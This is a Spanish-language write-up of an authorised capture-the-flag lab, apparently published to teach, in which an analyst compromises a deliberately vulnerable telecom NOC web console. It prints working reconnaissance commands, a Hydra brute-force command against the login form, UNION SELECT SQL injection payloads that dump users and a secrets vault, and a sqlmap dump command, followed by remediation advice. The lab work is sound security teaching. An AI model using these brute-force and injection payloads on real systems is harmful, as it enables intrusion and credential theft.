# AEGIS Telecom NOC — Write-up de auditoría ofensiva

**Laboratorio:** `cisco-aegis-sqli` (Whoami-Labs)  
**Objetivo:** `172.17.0.2`  
**Analista:** chifay  
**Fecha:** 03 de diciembre de 2026  
**Modalidad:** caja negra  
**Alcance:** cadena web (80/tcp) y telemetría (8080/tcp)  
**Riesgo global:** CRÍTICO

> **Aviso.** Este write-up documenta pruebas realizadas en un laboratorio autorizado y deliberadamente
> vulnerable. Las credenciales, flags y demás secretos han sido redactados; las capturas están difuminadas.
> No utilices estas técnicas fuera de un entorno con autorización expresa.

---

## 1. Resumen

AEGIS es una consola NOC que permite consultar el estado de nodos de telecomunicaciones. La cadena web se
comprometió de extremo a extremo combinando dos debilidades:

1. **Credenciales débiles** en `/auth.php`, recuperadas con Hydra y `rockyou.txt`.
2. **SQL Injection** autenticada en `/nodes.php?node=`, explotable con `UNION SELECT`.

La cadena permitió volcar usuarios, contraseñas, nodos y la bóveda `aegis_vault`. Este write-up documenta
únicamente la cadena web.

| Indicador | Resultado |
|---|---|
| Puertos identificados | 22/tcp OpenSSH (fuera del alcance) · 80/tcp Apache/PHP 8.2.36 · 8080/tcp Python SimpleHTTPServer |
| Acceso inicial | Hydra HTTP + `rockyou.txt` → cuenta `noc_admin` |
| Vulnerabilidad principal | SQL Injection UNION de 4 columnas en `nodes.php` |
| Flags | 3 flags del laboratorio (contenido redactado) |
| Impacto | Confidencialidad de la base de datos comprometida; integridad y disponibilidad no alteradas |

---

## 2. Reconocimiento

```bash
nmap -sT -Pn -p- --min-rate 2000 -T4 172.17.0.2
nmap -sT -Pn -sV -sC -p22,80,8080 172.17.0.2
```

Resultado:

- `22/tcp` — OpenSSH 10.0p2 Debian; identificado pero fuera del alcance de este write-up.
- `80/tcp` — Apache HTTP Server con PHP 8.2.36.
- `8080/tcp` — Python SimpleHTTPServer 3.13.5 (telemetría).

El análisis se centra en la aplicación web expuesta en `80/tcp` y en el servicio auxiliar de telemetría.

![Reconocimiento Nmap](images/01_reconocimiento_nmap.png)

---

## 3. Enumeración web

```bash
whatweb -a 3 http://172.17.0.2/
gobuster dir -u http://172.17.0.2/ -w /usr/share/wordlists/dirb/common.txt -x php -t 40 -q -b 403,404
curl -s http://172.17.0.2:8080/
nikto -h http://172.17.0.2/ -maxtime 120s
```

Rutas y servicios identificados:

- `/auth.php` — formulario de login
- `/panel.php` — panel autenticado
- `/logout.php` — cierre de sesión
- `/nodes.php` — consulta de nodos (descubierto desde el panel)
- `8080/tcp` — telemetría en JSON

![Enumeración web](images/02_enumeracion_web.png)

---

## 4. Fase 3 — Fuerza bruta HTTP con Hydra

El formulario de login no aplicaba bloqueo por intentos. Se lanzó Hydra contra `noc_admin` con
`rockyou.txt`:

```bash
hydra -l noc_admin -P /usr/share/wordlists/rockyou.txt -f -t 16 172.17.0.2 \
  http-post-form "/auth.php:username=^USER^&password=^PASS^:F=Acceso denegado"
```

La contraseña se recuperó en **55 segundos** con 16 tareas. La credencial se valida en el panel:

```bash
curl -s -i -c cookies.txt -d "username=noc_admin&password=<PASSWORD>" http://172.17.0.2/auth.php
curl -s -b cookies.txt http://172.17.0.2/panel.php
```

El panel muestra la primera flag:

```text
CISCO_AEGIS{••••••••••••••••••••••}
```

![Hydra HTTP](images/07_hydra_noc_admin.png)

![Acceso al panel](images/03_login_panel_flag.png)

---

## 5. SQL Injection en `nodes.php`

El parámetro `node` se concatenaba en una consulta SQLite. Una comilla simple generaba un error visible:

```bash
curl -s -b cookies.txt "http://172.17.0.2/nodes.php?node=%27"
```

La consulta tenía cuatro columnas y admitía `UNION SELECT`. Los payloads utilizados fueron:

```sql
zzz' UNION SELECT id,username,password,role FROM users-- -
zzz' UNION SELECT 1,key_name,key_value,'LEAK' FROM aegis_vault-- -
```

El volcado reveló dos usuarios con contraseñas en texto claro, la flag de nodos y la flag final:

```text
CISCO_AEGIS{••••••••••••••••••••••}
CISCO_AEGIS{••••••••••••••••••••••}
```

![SQLi manual](images/04_sqli_manual_dump.png)

También se confirmó con sqlmap:

```bash
sqlmap -u "http://172.17.0.2/nodes.php?node=core" \
  --cookie="PHPSESSID=<SID>" -p node --dbms=sqlite --batch --dump -T aegis_vault
```

![sqlmap](images/05_sqlmap_dump.png)

---

## 6. Cadena de ataque web

```text
Recon → Enumeración → Hydra HTTP → SQLi → Vault
Nmap     Web/rutas     noc_admin    nodes.php  flags
```

| Fase | Acción | Resultado |
|---|---|---|
| Reconocimiento | Nmap completo | 22, 80 y 8080 |
| Enumeración | WhatWeb, Gobuster, cURL | `auth.php`, `panel.php`, `nodes.php` |
| Acceso inicial | Hydra HTTP + `rockyou.txt` | Sesión en el panel |
| SQLi | UNION de 4 columnas | Usuarios, nodos y vault |
| Exfiltración | Volcado de `users` y `aegis_vault` | Credenciales y flags del laboratorio |

---

## 7. Hallazgos y remediación

| ID | Hallazgo | Severidad | CVSS | Remediación |
|---|---|---|---|---|
| F-01 | Credenciales débiles en la consola NOC | Crítica | 9.8 | Política de contraseñas, MFA, bloqueo por intentos |
| F-02 | SQL Injection en `nodes.php` | Alta | 7.7 | Consultas preparadas, lista blanca, errores genéricos |
| F-03 | Secretos en texto claro y BD legible | Alta | 6.5 | Hash Argon2id/bcrypt, permisos 0600, gestor de secretos |
| F-04 | Sesión y cookies débiles | Media | 5.4 | Regenerar sesión, `HttpOnly`/`Secure`/`SameSite`, CSRF, TLS |
| F-05 | Divulgación de versiones y hardening HTTP | Baja | 3.7 | Ocultar versiones, cabeceras, TLS/HSTS, restringir 8080 |

### Prioridades

1. **P0 (0–24 h):** rotar credenciales, invalidar sesiones, corregir la SQLi y restringir los servicios.
2. **P1 (1–7 días):** hash de contraseñas, permisos de la base, cookies seguras y TLS.
3. **P2 (30 días):** MFA, WAF, SIEM, SAST/DAST, escaneo de secretos y revisión de dependencias.

---

## 8. Conclusión

El laboratorio demuestra cómo dos debilidades clásicas —credenciales débiles e inyección SQL— permiten el
compromiso total de la aplicación web cuando se combinan con una superficie de administración expuesta. La
lección principal es que la autenticación fuerte, las consultas preparadas y la gestión segura de secretos
deben aplicarse en conjunto: corregir solo una de las capas no habría evitado la cadena completa.

La flag final se obtuvo por inyección SQL, sin necesidad de acceso al sistema operativo:

**Flag final (redactada):** `CISCO_AEGIS{••••••••••••••••••••••}`

---

## Anexo — Herramientas

- Nmap 7.991
- WhatWeb / Nikto 2.6.1
- Gobuster
- Hydra 9.7 (HTTP)
- cURL
- sqlmap

## Anexo — Nota sobre las capturas

Las capturas se obtuvieron en una terminal real de Kali Linux y posteriormente se difuminaron las
credenciales, sesiones y el contenido interno de las flags para su publicación. Los valores completos no
forman parte de este repositorio público.
